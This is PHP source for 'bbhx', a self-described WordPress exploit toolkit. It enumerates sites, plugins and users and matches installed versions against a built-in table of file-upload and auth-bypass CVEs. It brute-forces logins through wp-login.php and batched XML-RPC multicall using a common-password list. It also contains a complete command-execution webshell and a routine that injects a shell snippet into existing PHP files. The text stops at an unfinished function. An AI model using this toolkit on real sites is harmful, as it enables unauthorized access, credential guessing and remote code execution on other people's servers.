<?php
/**
 *  bbhx — WordPress Exploit Toolkit
 *  =====================================
 *  Konsep: recon WordPress -> cari vuln -> masuk (brute / auth / vuln) -> bbhx (webshell)
 *
 *  Actions : scan | vuln | enum | brute | shell | cmd | exploit | selftest
 *
 *  Contoh:
 *    php bbhx.php -u http://site.com
 *    php bbhx.php -u http://site.com brute -U admin -P @wordlist.txt
 *    php bbhx.php -u http://site.com shell -U admin -P admin123
 *    php bbhx.php -u http://site.com cmd --cmd "whoami"
 */

// ------------------------------------------------------------------ globals
define('BBHX_VERSION', '2.4.0');

$G = [
    'color' => true,
    'json'  => false,
    'data'  => [],
    'debug' => false,
];

// ------------------------------------------------------------------ helpers
function has($hay, $needle) {
    return $hay !== null && $hay !== false && strpos((string) $hay, (string) $needle) !== false;
}
function starts_with($s, $p) {
    return strncmp((string) $s, (string) $p, strlen((string) $p)) === 0;
}
/** list option: "a,b,c" atau "@file.txt" */
function arr($v) {
    $v = trim((string) $v);
    if ($v === '') return [];
    if (starts_with($v, '@')) {
        $f = substr($v, 1);
        if (!is_file($f)) { fwrite(STDERR, "file tidak ditemukan: $f\n"); exit(1); }
        $lines = file($f, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
        $out = [];
        foreach ($lines as $l) { $l = trim($l); if ($l !== '' && $l[0] !== '#') $out[] = $l; }
        return $out;
    }
    $out = [];
    foreach (explode(',', $v) as $x) { $x = trim($x); if ($x !== '') $out[] = $x; }
    return $out;
}
function record($k, $v) { global $G; $G['data'][$k] = $v; }

// ------------------------------------------------------------------ output
function col($s, $c) {
    global $G;
    if (!$G['color']) return (string) $s;
    $map = ['r' => '31', 'g' => '32', 'y' => '33', 'b' => '34', 'm' => '35', 'c' => '36', 'w' => '37', 'br' => '90', 'B' => '1'];
    $code = $map[$c] ?? '0';
    return "\033[" . $code . 'm' . $s . "\033[0m";
}
function say($tag, $msg, $c = 'w') { global $G; if ($G['json']) return; fwrite(STDOUT, $tag . ' ' . col($msg, $c) . PHP_EOL); }
function ok($m)   { say(col('[+]', 'g'), $m, 'g'); }
function info($m) { say(col('[*]', 'c'), $m, 'w'); }
function warn($m) { say(col('[!]', 'y'), $m, 'y'); }
function bad($m)  { say(col('[-]', 'r'), $m, 'r'); }
function dim($m)  { say(col('   .', 'br'), $m, 'br'); }
function head($m) { global $G; if ($G['json']) return; fwrite(STDOUT, PHP_EOL . col('== ' . $m . ' ==', 'B') . PHP_EOL); }
function dbg($m)  { global $G; if ($G['debug']) fwrite(STDERR, col('[dbg] ' . $m, 'br') . PHP_EOL); }

// ------------------------------------------------------------------ HTTP
class Http {
    public $base;
    public $cookieFile;
    public $ua;
    public $timeout;

    public function __construct($base, $timeout = 20, $ua = '') {
        $this->base = rtrim($base, '/');
        $this->timeout = max(5, (int) $timeout);
        $this->ua = $ua !== '' ? $ua
            : 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36';
        $this->cookieFile = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_' . md5($this->base) . '.jar';
        @unlink($this->cookieFile);
    }

    public function u($path) { return $this->base . '/' . ltrim((string) $path, '/'); }

    /** URL relatif (mis. hasil elFinder "/wp-content/plugins/.../lib/php/../files/x.php") -> absolut + rapikan ".." */
    public function abs($url) {
        $url = (string) $url;
        if ($url === '') return '';
        if (preg_match('#^https?://#i', $url)) return preg_replace('#/[^/]+/\.\./#', '/', $url);
        $url = preg_replace('#/[^/]+/\.\./#', '/', $url);
        if ($url[0] === '/') {
            $p = parse_url($this->base);
            $origin = ($p['scheme'] ?? 'http') . '://' . ($p['host'] ?? '') . (isset($p['port']) ? ':' . $p['port'] : '');
            return $origin . $url;
        }
        return $this->base . '/' . ltrim($url, '/');
    }

    public function reset_cookies() { @unlink($this->cookieFile); }

    public function has_cookie($needle) {
        if (!is_file($this->cookieFile)) return false;
        foreach (file($this->cookieFile, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES) as $line) {
            if ($line === '') continue;
            if ($line[0] === '#') {
                if (starts_with($line, '#HttpOnly_')) $line = substr($line, 1);
                else continue;
            }
            $parts = explode("\t", $line);
            if (count($parts) >= 7 && has($parts[5], $needle)) return true;
        }
        return false;
    }

    public function request($url, $post = null, $files = null, $headers = []) {
        $ch = curl_init();
        $hdrs = [];
        curl_setopt($ch, CURLOPT_HEADERFUNCTION, function ($ch, $h) use (&$hdrs) {
            $p = explode(':', $h, 2);
            if (count($p) === 2) $hdrs[strtolower(trim($p[0]))] = trim($p[1]);
            return strlen($h);
        });
        curl_setopt_array($ch, [
            CURLOPT_URL            => $url,
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_FOLLOWLOCATION => true,
            CURLOPT_MAXREDIRS      => 10,
            CURLOPT_TIMEOUT        => $this->timeout,
            CURLOPT_CONNECTTIMEOUT => min(10, $this->timeout),
            CURLOPT_USERAGENT      => $this->ua,
            CURLOPT_COOKIEJAR      => $this->cookieFile,
            CURLOPT_COOKIEFILE     => $this->cookieFile,
            CURLOPT_ENCODING       => '',
            CURLOPT_SSL_VERIFYPEER => false,
            CURLOPT_SSL_VERIFYHOST => 0,
            CURLOPT_HTTPHEADER     => array_values(array_filter($headers)),
        ]);
        if ($post !== null) {
            curl_setopt($ch, CURLOPT_POST, true);
            curl_setopt($ch, CURLOPT_POSTFIELDS, $post);
        }
        if ($files !== null) {
            curl_setopt($ch, CURLOPT_POST, true);
            curl_setopt($ch, CURLOPT_POSTFIELDS, $files);
        }
        $t0     = microtime(true);
        $resp   = curl_exec($ch);
        $t1     = microtime(true);
        $code   = (int) curl_getinfo($ch, CURLINFO_RESPONSE_CODE);
        $effUrl = (string) curl_getinfo($ch, CURLINFO_EFFECTIVE_URL);
        $err    = curl_error($ch);
        curl_close($ch);
        if ($resp === false) {
            dbg("curl error: $err ($url)");
            return ['code' => 0, 'body' => '', 'headers' => $hdrs, 'url' => $effUrl ?: $url, 'error' => $err, 't0' => $t0, 't1' => $t1, 'time' => $t1 - $t0];
        }
        return ['code' => $code, 'body' => $resp, 'headers' => $hdrs, 'url' => $effUrl ?: $url, 'error' => null, 't0' => $t0, 't1' => $t1, 'time' => $t1 - $t0];
    }
}

// ------------------------------------------------------------------ recon
function detect_wordpress(Http $h) {
    $res = ['is_wp' => false, 'version' => null, 'version_src' => null, 'readme' => false, 'login' => false];
    $home = $h->request($h->u('/'));
    $b = $home['body'];
    record('home_code', $home['code']);
    record('server', $home['headers']['server'] ?? null);
    if (has($b, 'wp-content') || has($b, 'wp-includes') || has($b, '/wp-login.php') || has($b, 'wp-embed')) {
        $res['is_wp'] = true;
    }
    if (preg_match('/<meta[^>]+name=["\']generator["\'][^>]+content=["\']WordPress\s*([0-9][0-9.]*)/i', $b, $m)) {
        $res['version'] = $m[1]; $res['version_src'] = 'meta generator';
    } elseif (preg_match('/<meta[^>]+content=["\']WordPress\s*([0-9][0-9.]*)["\'][^>]+name=["\']generator/i', $b, $m)) {
        $res['version'] = $m[1]; $res['version_src'] = 'meta generator';
    }
    if (!$res['version']) {
        $feed = $h->request($h->u('/feed/'));
        if ($feed['code'] === 200 && preg_match('/<generator>[^<]*\?v=([0-9][0-9.]*)/i', $feed['body'], $m)) {
            $res['version'] = $m[1]; $res['version_src'] = 'rss feed';
        }
    }
    $readme = $h->request($h->u('/readme.html'));
    $res['readme'] = ($readme['code'] === 200);
    if (!$res['version'] && $res['readme'] && preg_match('/Version\s*([0-9][0-9.]*)/i', $readme['body'], $m)) {
        $res['version'] = $m[1]; $res['version_src'] = 'readme.html';
    }
    $login = $h->request($h->u('/wp-login.php'));
    $res['login'] = ($login['code'] === 200);
    $res['home'] = $home;
    $rec = $res; unset($rec['home']);
    record('wp', $rec);
    return $res;
}

function probe_plugin_slugs() {
    return [
        'wp-file-manager', 'simple-file-list', 'theme-file-manager', 'file-manager',
        'revslider', 'woocommerce', 'elementor', 'elementor-pro', 'pro-elements',
        'forminator', 'ninja-forms', 'ninja-forms-uploads', 'acf', 'acf-extended',
        'the-events-calendar', 'activitypub', 'gravityforms', 'wp-rocket',
        'contact-form-7', 'wordpress-seo',
        'wp-symposium', 'akismet', 'hello-dolly', 'classic-editor',
        'wp-fastest-cache', 'litespeed-cache', 'wordfence', 'updraftplus', 'jetpack',
    ];
}

/** file statis (non-.php) penanda plugin: kalau non-404 = plugin terpasang */
function probe_plugin_statics($slug) {
    $map = [
        'wp-file-manager'  => ['readme.txt'],
        'simple-file-list' => ['readme.txt'],
        'revslider'        => ['release_log.txt', 'readme.txt'],   // premium: release_log.txt
        'wp-symposium'     => ['readme.txt'],
        'pro-elements'     => ['changelog.txt', 'license.txt', 'readme.txt'], // readme.txt 0 byte, changelog ada
        'elementor-pro'    => ['readme.txt', 'changelog.txt', 'license.txt'],
        'forminator'       => ['readme.txt'],
        'ninja-forms'      => ['readme.txt'],
        'ninja-forms-uploads' => ['readme.txt'],
        'acf-extended'     => ['readme.txt', 'changelog.txt'],
        'the-events-calendar' => ['readme.txt', 'changelog.txt'],
        'activitypub'      => ['readme.txt'],
        'gravityforms'     => ['readme.txt'],
        'wp-rocket'        => ['readme.txt'],
    ];
    return $map[$slug] ?? [];
}

/** file utama plugin (.php) — non-404 = plugin terpasang (kalau server nge-serve/eksekusi file .php) */
function probe_plugin_files($slug) {
    $map = [
        'wp-file-manager'    => ['file_folder_manager.php', 'lib/php/connector.minimal.php'],
        'simple-file-list'   => ['ee-simple-file-list.php', 'ee-upload-engine.php'],
        'revslider'          => ['revslider.php'],
        'wp-symposium'       => ['wp-symposium.php', 'server/php/index.php'],
        'pro-elements'       => ['pro-elements.php'],   // PRO Elements: readme.txt kosong, versi dari header file utama
        'elementor-pro'      => ['elementor-pro.php'],  // Elementor Pro
        'forminator'         => ['forminator.php'],
        'ninja-forms-uploads' => ['file-uploads.php'],
        'acf-extended'       => ['acf-extended.php'],
    ];
    return $map[$slug] ?? [];
}

function enum_plugins(Http $h, $homeBody) {
    $pageSlugs = [];
    preg_match_all('#wp-content/plugins/([A-Za-z0-9_.-]+)/#', (string) $homeBody, $m);
    foreach ($m[1] as $s) $pageSlugs[$s] = true;
    $login = $h->request($h->u('/wp-login.php'));
    preg_match_all('#wp-content/plugins/([A-Za-z0-9_.-]+)/#', $login['body'], $m2);
    foreach ($m2[1] as $s) $pageSlugs[$s] = true;

    $union = $pageSlugs;
    foreach (probe_plugin_slugs() as $s) $union[$s] = true;

    $plugins = [];
    foreach (array_keys($union) as $s) {
        $version = null; $readme = false; $fileFound = false;
        $r = $h->request($h->u("/wp-content/plugins/$s/readme.txt"));
        if ($r['code'] === 200 && !preg_match('/<html/i', substr($r['body'], 0, 300))) {
            $readme = true;
            if (preg_match('/^\s*Stable tag:\s*([0-9][^\r\n]*)/mi', $r['body'], $mm)) $version = trim($mm[1]);
        }
        if ($version === null && $s === 'revslider') {
            // revslider premium: gak ada readme.txt; versi ada di release_log.txt
            $rl = $h->request($h->u('/wp-content/plugins/revslider/release_log.txt'));
            if ($rl['code'] === 200 && preg_match('/^\s*version\s+([0-9][0-9.]*)/mi', $rl['body'], $mm)) $version = $mm[1];
        }
        if ($s === 'forminator' && $readme && preg_match('/==\s*Changelog\s*==(.*)$/is', $r['body'], $cm)
            && preg_match('/(?:^|\n)\s*=\s*([0-9][0-9.]*)\s*\(/', $cm[1], $vm)) {
            // Stable tag di readme Forminator bisa basi (1.56.0 padahal isi 1.56.1) -> changelog teratas lebih akurat
            $version = $vm[1];
        }
        // 1) file statis (readme/changelog/license/release_log) -> non-404 = plugin terpasang
        foreach (probe_plugin_statics($s) as $rel) {
            if ($rel === 'readme.txt' && $readme) continue; // udah dicek di atas
            $st = $h->request($h->u("/wp-content/plugins/$s/$rel"));
            if ($st['code'] !== 404) { $fileFound = true; break; }
        }
        // 2) file utama .php: dihitung TERPASANG hanya kalau code 200 (server nge-serve / nge-eksekusi .php).
        //    403/401 (mis. nginx deny rule utk .php di wp-content) = tidak conclusif -> jangan dipakai sbg bukti.
        $markers = probe_plugin_files($s);
        if ($markers && $version === null) {
            foreach ($markers as $rel) {
                $f = $h->request($h->u("/wp-content/plugins/$s/$rel"));
                if ($f['code'] !== 200) continue;
                $fileFound = true;
                if ($version === null && preg_match('/^\s*\*?\s*Version:\s*([0-9][0-9.]*)/mi', $f['body'], $mm)) $version = $mm[1];
                break;
            }
        }
        if ($version === null) {
            // changelog.txt: versi = heading pertama ("= 4.4.4 - 2026-12-21 =" gaya Elementor,
            // "#### 4.1.0 - 2026-05-26" gaya PRO Elements). readme.txt pro-elements ukurannya 0 byte.
            $cl = $h->request($h->u("/wp-content/plugins/$s/changelog.txt"));
            if ($cl['code'] === 200 && preg_match('/(?:^|\n)\s*(?:=+|#{1,6})?\s*([0-9][0-9.]*)\s+-\s*\d{4}/', substr($cl['body'], 0, 6000), $mm)) $version = $mm[1];
        }
        if ($readme || $fileFound || isset($pageSlugs[$s])) {
            $plugins[$s] = [
                'version' => $version,
                'readme'  => $readme,
                'source'  => isset($pageSlugs[$s]) ? 'page' : ($fileFound ? 'file' : 'probe'),
            ];
        }
    }
    ksort($plugins);
    return $plugins;
}

/** cek khusus wp-file-manager: terpasang atau tidak + connector elFinder unauth kebuka atau tidak */
function wfm_check(Http $h, array $plugins = []) {
    $res = [
        'plugin'           => isset($plugins['wp-file-manager']),
        'version'          => $plugins['wp-file-manager']['version'] ?? null,
        'source'           => $plugins['wp-file-manager']['source'] ?? null,
        'main_code'        => null,
        'connector_code'   => null,
        'connector_unauth' => false,
    ];
    if (!$res['plugin']) {
        $r = $h->request($h->u('/wp-content/plugins/wp-file-manager/file_folder_manager.php'));
        $res['main_code'] = $r['code'];
        // sama kayak enum_plugins: 403 (mis. nginx deny .php) bukan bukti plugin ada; cuma 200 yang dihitung
        if ($r['code'] === 200) { $res['plugin'] = true; $res['source'] = 'file'; }
    }
    $c = $h->request($h->u('/wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php'));
    $res['connector_code'] = $c['code'];
    if ($c['code'] === 200) {
        $res['connector_unauth'] = true;
        if (!$res['plugin']) { $res['plugin'] = true; $res['source'] = 'connector'; }
    }
    return $res;
}

function print_wfm($wfm) {
    head('WP-FILE-MANAGER');
    if (empty($wfm['plugin'])) {
        dim('plugin wp-file-manager: TIDAK terdeteksi (readme.txt & file utama gak ada / diblok: main=' . ($wfm['main_code'] ?? '?') . ')');
        return;
    }
    $ver = !empty($wfm['version']) ? ' versi ' . $wfm['version'] : ' (versi tidak diketahui)';
    ok('plugin wp-file-manager TERDETEKSI' . $ver . ' [' . ($wfm['source'] ?? '?') . ']');
    if (!empty($wfm['version']) && version_compare($wfm['version'], '6.8', '<=')) {
        say(col('[x]', 'm'), 'versi <= 6.8 -> rentan CVE-2020-25213 (elFinder unauth upload)', 'y');
    }
    if (!empty($wfm['connector_unauth'])) {
        say(col('[x]', 'm'), 'connector.minimal.php code 200 -> jalur elFinder unauth kemungkinan TERBUKA (coba: shell)', 'y');
    } else {
        dim('connector.minimal.php code ' . ($wfm['connector_code'] ?? '?') . ' -> jalur unauth elFinder tertutup/tidak ada (butuh kredensial)');
    }
}

function enum_themes(Http $h, $homeBody) {
    $themes = [];
    preg_match_all('#wp-content/themes/([A-Za-z0-9_.-]+)/#', (string) $homeBody, $m);
    foreach (array_unique($m[1]) as $t) {
        $v = null;
        $r = $h->request($h->u("/wp-content/themes/$t/style.css"));
        if ($r['code'] === 200 && preg_match('/^\s*Version:\s*([^\r\n]+)/mi', $r['body'], $mm)) $v = trim($mm[1]);
        $themes[$t] = ['version' => $v];
    }
    return $themes;
}

function enum_users(Http $h) {
    $users = [];
    $r = $h->request($h->u('/wp-json/wp/v2/users?per_page=100'));
    if ($r['code'] === 200) {
        $j = json_decode($r['body'], true);
        if (is_array($j)) {
            foreach ($j as $u) {
                $slug = $u['slug'] ?? ($u['name'] ?? null);
                if ($slug) $users[$slug] = ['name' => $u['name'] ?? '', 'link' => $u['link'] ?? '', 'source' => 'wp-json'];
            }
        }
    }
    for ($i = 1; $i <= 5; $i++) {
        $r = $h->request($h->u('/?author=' . $i));
        if ($r['code'] === 404) break;
        $slug = null;
        if (preg_match('#/author/([A-Za-z0-9_.-]+)#', $r['url'], $m)) {
            $slug = $m[1];
        } elseif (preg_match('/<body[^>]*\bclass=["\']([^"\']+)["\']/i', $r['body'], $bm)) {
            // kelas body: "archive author author-<slug> author-<id> ..." (jangan ambil author-card dsb dari elemen lain)
            $tokens = preg_split('/\s+/', trim($bm[1]));
            $cand = [];
            foreach ($tokens as $i => $tok) {
                if (preg_match('/^author-([A-Za-z0-9_-]+)$/', $tok, $tm) && !ctype_digit($tm[1])) $cand[] = [$i, $tm[1]];
            }
            if ($cand) {
                $slug = $cand[0][1];
                // kalau ada pasangan author-<slug> lalu author-<id> (angka), itu yang paling akurat
                foreach ($cand as $c) {
                    $next = $tokens[$c[0] + 1] ?? '';
                    if (preg_match('/^author-\d+$/', $next)) { $slug = $c[1]; break; }
                }
            }
        }
        if ($slug && !isset($users[$slug])) {
            $users[$slug] = ['name' => '', 'link' => $r['url'], 'source' => 'author archive'];
        }
    }
    return $users;
}

function find_uploads(Http $h, $homeBody) {
    $res = ['url' => $h->u('/wp-content/uploads/'), 'code' => 0, 'listing' => false, 'paths' => []];
    preg_match_all('#wp-content/uploads/([0-9]{4}/[0-9]{2})#', (string) $homeBody, $m);
    $res['paths'] = array_values(array_unique($m[1]));
    $r = $h->request($res['url']);
    $res['code'] = $r['code'];
    if ($r['code'] === 200 && (has($r['body'], 'Index of') || preg_match('/<title>[^<]*uploads/i', $r['body']))) {
        $res['listing'] = true;
    }
    return $res;
}

function misc_checks(Http $h) {
    $c = ['xmlrpc' => false, 'wp_json' => false, 'debug_log' => false, 'config_backups' => []];
    $x = $h->request($h->u('/xmlrpc.php'));
    $c['xmlrpc'] = ($x['code'] === 200 || $x['code'] === 405 || has($x['body'], 'XML-RPC'));
    $j = $h->request($h->u('/wp-json/'));
    $c['wp_json'] = ($j['code'] === 200);
    $d = $h->request($h->u('/wp-content/debug.log'));
    $c['debug_log'] = ($d['code'] === 200 && strlen(trim($d['body'])) > 0);
    foreach (['wp-config.php.bak', 'wp-config.bak', 'wp-config.txt', 'wp-config.php~', '.wp-config.php.swp', 'wp-config.php.old', 'wp-config.php.save', 'wp-config.inc'] as $f) {
        $r = $h->request($h->u('/' . $f));
        if ($r['code'] === 200 && !has($r['headers']['content-type'] ?? '', 'text/html')) $c['config_backups'][] = $f;
    }
    return $c;
}

// ------------------------------------------------------- vuln db (built-in, curated)
function vuln_db() {
    return [
        'core' => [
            ['max' => '4.7.1', 'title' => 'REST API: unauthenticated post/page edit (content injection)', 'cve' => 'CVE-2017-5487', 'type' => 'RCE-ish'],
        ],
        'plugins' => [
            ['slug' => 'wp-file-manager',  'max' => '6.8',    'title' => 'elFinder unauthenticated arbitrary file upload',        'cve' => 'CVE-2020-25213', 'type' => 'Upload -> RCE'],
            ['slug' => 'simple-file-list', 'max' => '4.2.2',  'title' => 'Upload .png lalu rename ke .php (unauth)',              'cve' => 'CVE-2020-36847', 'type' => 'Upload -> RCE'],
            ['slug' => 'revslider',        'max' => '3.0.95', 'title' => 'AJAX update_plugin zip upload (unauth)',                'cve' => 'CVE-2014-9735',  'type' => 'Upload -> RCE'],
            ['slug' => 'wp-symposium',     'max' => '14.11',  'title' => 'UploadHandler arbitrary file upload (unauth)',          'cve' => 'CVE-2014-10021', 'type' => 'Upload -> RCE'],
            ['slug' => 'pro-elements',     'max' => '4.2.1',  'title' => 'Elementor Form File Upload: file kosong di index 0 bikin validasi return -> upload .php unauth', 'cve' => 'CVE-2026-32475', 'type' => 'Upload -> RCE'],
            ['slug' => 'elementor-pro',    'max' => '4.2.1',  'title' => 'Elementor Pro Form File Upload: file kosong di index 0 bikin validasi return -> upload .php unauth', 'cve' => 'CVE-2026-32475', 'type' => 'Upload -> RCE'],
            ['slug' => 'forminator',       'max' => '1.56.1', 'title' => 'Forminator custom form: forged Select record -> upload .php unauth',                    'cve' => 'CVE-2026-15748', 'type' => 'Upload -> RCE'],
            ['slug' => 'ninja-forms-uploads', 'max' => '3.3.26', 'title' => 'Ninja Forms File Uploads: POST temp-name (image_jpg) dipakai mentah -> traversal/ekstensi bypass unauth', 'cve' => 'CVE-2026-0740', 'type' => 'Upload -> RCE'],
            ['slug' => 'acf-extended',     'max' => '0.9.1.1', 'title' => 'ACF Extended: form[render] callable -> call_user_func_array(wp_insert_user) = bikin admin unauth', 'cve' => 'CVE-2025-13486', 'type' => 'Auth Bypass -> RCE'],
        ],
    ];
}

function vuln_hits(array $plugins, $wpVersion) {
    $db = vuln_db();
    $hits = [];
    if ($wpVersion) {
        foreach ($db['core'] as $v) {
            if (version_compare($wpVersion, $v['max'], '<=')) $hits[] = $v + ['target' => 'core ' . $wpVersion];
        }
    }
    foreach ($db['plugins'] as $v) {
        if (!isset($plugins[$v['slug']])) continue;
        $installed = $plugins[$v['slug']]['version'] ?? null;
        if ($installed === null) {
            $hits[] = $v + ['target' => $v['slug'] . ' (versi tidak diketahui)', 'unknown_version' => true];
        } elseif (version_compare($installed, $v['max'], '<=')) {
            $hits[] = $v + ['target' => $v['slug'] . ' ' . $installed];
        }
    }
    return $hits;
}

// ------------------------------------------------------------------ xmlrpc brute
function xml_str($s) { return htmlspecialchars((string) $s, ENT_XML1); }

function build_multicall(array $combos) {
    $items = '';
    foreach ($combos as $c) {
        $items .= '<value><struct>'
            . '<member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member>'
            . '<member><name>params</name><value><array><data>'
            . '<value><string>' . xml_str($c[0]) . '</string></value>'
            . '<value><string>' . xml_str($c[1]) . '</string></value>'
            . '</data></array></value></member>'
            . '</struct></value>';
    }
    return '<?xml version="1.0"?>'
        . '<methodCall><methodName>system.multicall</methodName><params><param><value><array><data>'
        . $items . '</data></array></value></param></params></methodCall>';
}

function parse_multicall($body) {
    if (!function_exists('simplexml_load_string')) return null;
    $xml = @simplexml_load_string($body);
    if (!$xml) return null;
    $results = $xml->xpath('/methodResponse/params/param[1]/value/array/data/value');
    if (!$results) return null;
    $out = [];
    foreach ($results as $r) {
        $fault = $r->xpath('.//member[name="faultString"]');
        $out[] = ['ok' => !$fault, 'error' => $fault ? trim((string) $fault[0]->value->string) : null];
    }
    return $out;
}

function wp_login(Http $h, $u, $p) {
    $h->reset_cookies();
    $h->request($h->u('/wp-login.php'), http_build_query([
        'log'         => $u,
        'pwd'         => $p,
        'wp-submit'   => 'Log In',
        'redirect_to' => $h->u('/wp-admin/'),
        'testcookie'  => '1',
    ]), null, ['Cookie: wordpress_test_cookie=WP+Cookie+check']);
    return $h->has_cookie('wordpress_logged_in');
}

function brute_login(Http $h, array $combos) {
    $found = [];
    $total = count($combos);
    $i = 0;
    foreach ($combos as $c) {
        $i++;
        if ($i % 25 === 0 || $i === $total) info("progress brute: $i/$total");
        if (wp_login($h, $c[0], $c[1])) {
            $found[] = ['user' => $c[0], 'pass' => $c[1]];
            ok(sprintf('%s : %s', $c[0], $c[1]));
        }
    }
    return $found;
}

function brute_xmlrpc_one(Http $h, $u, $p) {
    $r = $h->request($h->u('/xmlrpc.php'), build_multicall([[$u, $p]]), null, ['Content-Type: text/xml']);
    $res = parse_multicall($r['body']);
    return is_array($res) && !empty($res[0]['ok']);
}

function brute_xmlrpc(Http $h, array $combos) {
    $found = [];
    $tested = [];
    $chunks = array_chunk($combos, 25);
    foreach ($chunks as $ci => $chunk) {
        info('multicall batch ' . ($ci + 1) . '/' . count($chunks) . ' (' . count($chunk) . ' kombinasi)');
        $body = build_multicall($chunk);
        $r = $h->request($h->u('/xmlrpc.php'), $body, null, ['Content-Type: text/xml']);
        $res = parse_multicall($r['body']);
        if ($res === null || count($res) !== count($chunk)) {
            warn('respons multicall tidak terbaca -> fallback wp-login.php');
            foreach (brute_login($h, $chunk) as $f) {
                $key = $f['user'] . "\0" . $f['pass'];
                if (!isset($tested[$key])) { $found[] = $f; $tested[$key] = true; }
            }
            continue;
        }
        $firstFault = null;
        foreach ($chunk as $i => $combo) {
            $key = $combo[0] . "\0" . $combo[1];
            if (!empty($res[$i]['ok'])) {
                if (!isset($tested[$key])) {
                    $found[] = ['user' => $combo[0], 'pass' => $combo[1]];
                    $tested[$key] = true;
                    ok(sprintf('%s : %s', $combo[0], $combo[1]));
                }
            } elseif ($firstFault === null) {
                $firstFault = $i;
            }
        }
        // WP 7.2+: begitu ada 1 login gagal di multicall, sisa percobaan di batch yang sama ikut ditolak.
        // Jadi kombinasi setelah fault pertama harus dites ulang satu-satu (1 combo per request).
        if ($firstFault !== null && $firstFault < count($chunk) - 1) {
            dbg('multicall: fault pertama di index ' . $firstFault . ', retest ' . (count($chunk) - $firstFault - 1) . ' kombinasi satu-satu');
            for ($i = $firstFault + 1; $i < count($chunk); $i++) {
                $combo = $chunk[$i];
                $key = $combo[0] . "\0" . $combo[1];
                if (isset($tested[$key])) continue;
                $tested[$key] = true;
                if (brute_xmlrpc_one($h, $combo[0], $combo[1])) {
                    $found[] = ['user' => $combo[0], 'pass' => $combo[1]];
                    ok(sprintf('%s : %s', $combo[0], $combo[1]));
                }
            }
        }
    }
    return $found;
}

function common_passwords() {
    return [
        'admin', 'admin123', 'admin1234', 'admin@123', 'Admin123', 'administrator',
        'password', 'password1', 'Password1', 'passw0rd', 'P@ssw0rd', 'P@ssw0rd1', 'pass',
        '123456', '1234567', '12345678', '123456789', '1234567890', '12345', '1234', '123',
        'qwerty', 'qwerty123', 'letmein', 'welcome', 'Welcome1', 'monkey', 'dragon',
        'shadow', 'sunshine', 'princess', 'login', 'master', 'abc123', 'iloveyou', 'trustno1',
        'wordpress', 'WordPress', 'wordpress1', 'wordpress123', 'wp', 'wpadmin',
        'changeme', 'secret', 'test', 'test123', 'demo', 'demo123', 'root', 'toor', 'user',
        'rahasia', 'indonesia', 'jakarta', 'bandung', 'surabaya', 'sayang', 'cintakamu',
        'ganteng', 'sunder', 'merdeka',
    ];
}

// ------------------------------------------------------------------ shell payload
function shell_code() {
    return <<<'PHP'
<?php
/**
 * bbhx webshell — pakai: ?bbhx=<command> atau POST bbhx=<command>
 */
if (isset($_GET['bbhx']) || isset($_POST['bbhx'])) {
    $cmd = isset($_GET['bbhx']) ? $_GET['bbhx'] : $_POST['bbhx'];
    header('Content-Type: text/plain; charset=utf-8');
    $out = null;
    if (function_exists('shell_exec')) { $out = @shell_exec($cmd . ' 2>&1'); }
    if ($out === null && function_exists('exec')) { $o = []; @exec($cmd . ' 2>&1', $o); $out = implode("\n", $o); }
    if ($out === null && function_exists('system')) { ob_start(); @system($cmd . ' 2>&1'); $out = (string) ob_get_clean(); }
    if ($out === null && function_exists('passthru')) { ob_start(); @passthru($cmd . ' 2>&1'); $out = (string) ob_get_clean(); }
    if ($out === null && function_exists('popen')) {
        $fh = @popen($cmd . ' 2>&1', 'r');
        if ($fh) { $out = ''; while (!feof($fh)) { $out .= (string) fread($fh, 4096); } pclose($fh); }
    }
    if ($out === null || $out === false) $out = '[bbhx] semua exec function disabled';
    echo $out;
    exit;
}
PHP;
}

function editor_inline_snippet() {
    return <<<'PHP'
 if (isset($_GET['bbhx'])) { $c = $_GET['bbhx']; header('Content-Type: text/plain'); if (function_exists('shell_exec')) { echo shell_exec($c . ' 2>&1'); } elseif (function_exists('system')) { system($c . ' 2>&1'); } exit; }

PHP;
}

/** sisipkan snippet setelah tag <?php pertama (biar tetap jalan walau ada guard ABSPATH / panggil fungsi WP) */
function inject_snippet($content) {
    $snippet = editor_inline_snippet();
    if (!preg_match('/<\?php\b/i', $content, $m, PREG_OFFSET_CAPTURE)) {
        return $content . "\n<?php" . $snippet . "?>\n";
    }
    $pos = $m[0][1] + strlen('<?php');
    $rest = substr($content, $pos);
    if (preg_match('/^\s*declare\s*\([^)]*\)\s*;/i', $rest, $dm)) $pos += strlen($dm[0]);
    return substr($content, 0, $pos) . $snippet . substr($content, $pos);
}

function editor_snippet() {
    return <<<'PHP'

<?php if (isset($_GET['bbhx'])) { $c = $_GET['bbhx']; header('Content-Type: text/plain'); if (function_exists('shell_exec')) { echo shell_exec($c . ' 2>&1'); } elseif (function_exists('system')) { system($c . ' 2>&1'); } exit; } ?>
PHP;
}

function local_shell_file() {
    $f = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_shell.php';
    file_put_contents($f, shell_code());
    return $f;
}

function zip_store_manual($zipPath, array $files) {
    $local = ''; $central = ''; $offset = 0;
    foreach ($files as $f) {
        list($name, $data) = $f;
        $crc = sprintf('%08X', crc32($data));
        $len = strlen($data);
        $local .= "\x50\x4b\x03\x04"
            . pack('v', 20) . pack('v', 0) . pack('v', 0) . pack('v', 0) . pack('v', 0)
            . pack('V', $crc) . pack('V', $len) . pack('V', $len)
            . pack('v', strlen($name)) . pack('v', 0)
            . $name . $data;
        $central .= "\x50\x4b\x01\x02"
            . pack('v', 20) . pack('v', 20) . pack('v', 0) . pack('v', 0) . pack('v', 0) . pack('v', 0)
            . pack('V', $crc) . pack('V', $len) . pack('V', $len)
            . pack('v', strlen($name)) . pack('v', 0) . pack('v', 0) . pack('v', 0) . pack('v', 0)
            . pack('V', 0) . pack('V', $offset)
            . $name;
        $offset += 30 + strlen($name) + $len;
    }
    $eocd = "\x50\x4b\x05\x06"
        . pack('v', 0) . pack('v', 0) . pack('v', count($files)) . pack('v', count($files))
        . pack('V', strlen($central)) . pack('V', strlen($local)) . pack('v', 0);
    return file_put_contents($zipPath, $local . $central . $eocd) !== false;
}

function plugin_zip_file() {
